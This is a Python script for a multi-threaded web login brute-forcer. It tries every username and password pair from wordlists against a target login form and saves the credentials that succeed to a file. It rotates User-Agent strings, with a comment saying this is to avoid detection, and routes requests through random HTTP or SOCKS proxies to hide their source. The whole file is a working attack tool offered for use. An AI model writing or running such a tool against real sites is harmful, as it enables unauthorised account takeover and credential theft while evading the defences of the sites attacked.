import requests
import argparse
import sys
import random
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock
from tqdm import tqdm

lock = Lock()  # Thread-safe output and file writing

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1"
]

def parse_args():
    """Parse command line arguments"""
    parser = argparse.ArgumentParser(description="🚀 Multi-threaded Web Login Bruteforcer with Proxy Support")
    parser.add_argument("--url", required=True, help="Target login URL")
    parser.add_argument("--userlist", required=True, help="File with usernames")
    parser.add_argument("--passlist", required=True, help="File with passwords")
    parser.add_argument("--userfield", default="username", help="Username field name")
    parser.add_argument("--passfield", default="password", help="Password field name")
    parser.add_argument("--fail-string", default="Invalid", help="String indicating failed login")
    parser.add_argument("--outfile", default="valid.txt", help="Output file for valid credentials")
    parser.add_argument("--threads", type=int, default=5, help="Number of threads (default: 5)")
    parser.add_argument("--delay", type=float, default=0, help="Delay between requests (seconds)")
    parser.add_argument("--stop-on-first", action="store_true", help="Stop after first valid credential")
    
    # NEW: Proxy arguments
    parser.add_argument("--proxy-list", help="File with proxies (one per line, format: http://ip:port or ip:port)")
    parser.add_argument("--proxy-type", default="http", choices=["http", "socks4", "socks5"], help="Proxy type (default: http)")
    
    return parser.parse_args()

def load_proxies(file_path):
    """Load proxies from file"""
    proxies = []
    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):  # Skip empty lines and comments
                    # Add scheme if not present
                    if not line.startswith(("http://", "https://", "socks4://", "socks5://")):
                        line = f"http://{line}"  # Default to http
                    proxies.append(line)
        print(f"[✓] Loaded {len(proxies)} proxies from {file_path}")
        return proxies
    except Exception as e:
        print(f"[!] Failed to load proxies: {e}")
        return []

def get_random_proxy(proxies):
    """Return random proxy from list"""
    if not proxies:
        return None
    return random.choice(proxies)

def test_proxy(proxy):
    """Test if proxy is working"""
    try:
        r = requests.get("http://httpbin.org/ip", proxies={"http": proxy, "https": proxy}, timeout=5)
        return r.status_code == 200
    except:
        return False

def try_login(args, user, password, session, pbar, proxies_list=None):
    """Test a single login/password pair with optional proxy"""
    
    # Random User-Agent to avoid detection
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
    }
    
    data = {args.userfield: user, args.passfield: password}
    
    # Setup proxy if available
    proxies = None
    proxy_addr = None
    if proxies_list:
        proxy_addr = get_random_proxy(proxies_list)
        if proxy_addr:
            proxies = {
                "http": proxy_addr,
                "https": proxy_addr
            }
    
    try:
        # Don't follow redirects automatically — we'll analyze them
        r = session.post(
            args.url, 
            data=data, 
            headers=headers, 
            proxies=proxies,
            timeout=10, 
            allow_redirects=False
        )
        
        success = False
        reason = ""
        
        # 1. Check for redirect
        if r.status_code == 302:
            success = True
            reason = "302 Redirect"
        elif r.status_code == 200:
            # 2. Check if fail string is missing
            if args.fail_string not in r.text:
                success = True
                reason = "No fail string in response"
        
        if success:
            with lock:
                print(f"\n[✅] SUCCESS! {user}:{password} [{reason}]" + (f" [Proxy: {proxy_addr}]" if proxy_addr else ""))
                # Save to output file
                with open(args.outfile, "a", encoding="utf-8") as f:
                    f.write(f"{user}:{password}\n")
            return True, user, password, reason
        else:
            return False, user, password, None
            
    except requests.exceptions.ProxyError:
        with lock:
            print(f"\n[!] Proxy error: {proxy_addr} — skipping")
        return False, user, password, None
    except Exception as e:
        with lock:
            print(f"\n[!] Error for {user}:{password} — {str(e)[:50]}")
        return False, user, password, None
    finally:
        pbar.update(1)  # Update progress bar

def main():
    args = parse_args()
    
    print(f"[*] Loading wordlists...")
    
    # Read usernames
    with open(args.userlist, "r", encoding="utf-8", errors="ignore") as f:
        users = [line.strip() for line in f if line.strip()]
    
    # Read passwords
    with open(args.passlist, "r", encoding="utf-8", errors="ignore") as f:
        passwords = [line.strip() for line in f if line.strip()]
    
    print(f"[*] Usernames: {len(users)}, Passwords: {len(passwords)}")
    print(f"[*] Total combinations: {len(users) * len(passwords)}")
    print(f"[*] Threads: {args.threads}")
    
    # Load proxies if specified
    proxies_list = None
    if args.proxy_list:
        proxies_list = load_proxies(args.proxy_list)
        if proxies_list:
            print(f"[*] Testing proxies (first 3)...")
            # Test first 3 proxies
            working = 0
            for p in proxies_list[:3]:
                if test_proxy(p):
                    working += 1
            print(f"[*] Proxy test: {working}/3 working")
        else:
            print("[!] No proxies loaded, continuing without proxies")
    
    print(f"[*] Mode: {'Stop on first success' if args.stop_on_first else 'Collect all valid'}")
    print("-" * 50)
    
    session = requests.Session()
    total = len(users) * len(passwords)
    found_creds = []
    found_flag = False  # For stop-on-first mode
    
    # Progress bar
    with tqdm(total=total, desc="🔄 Bruteforcing", unit="req", ncols=80) as pbar:
        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = []
            
            # Submit all tasks to thread pool
            for user in users:
                for password in passwords:
                    if args.stop_on_first and found_flag:
                        break
                    futures.append(
                        executor.submit(try_login, args, user, password, session, pbar, proxies_list)
                    )
                if args.stop_on_first and found_flag:
                    break
            
            # Collect results
            for future in as_completed(futures):
                success, user, pwd, reason = future.result()
                if success:
                    found_creds.append(f"{user}:{pwd}")
                    found_flag = True
                    if args.stop_on_first:
                        print("\n[*] Stopping due to --stop-on-first")
                        # Cancel remaining tasks
                        for f in futures:
                            f.cancel()
                        break
    
    print("-" * 50)
    if found_creds:
        print(f"[✅] Found credentials: {len(found_creds)}")
        for cred in found_creds:
            print(f"     {cred}")
    else:
        print("[❌] No credentials found")

if __name__ == "__main__":
    main()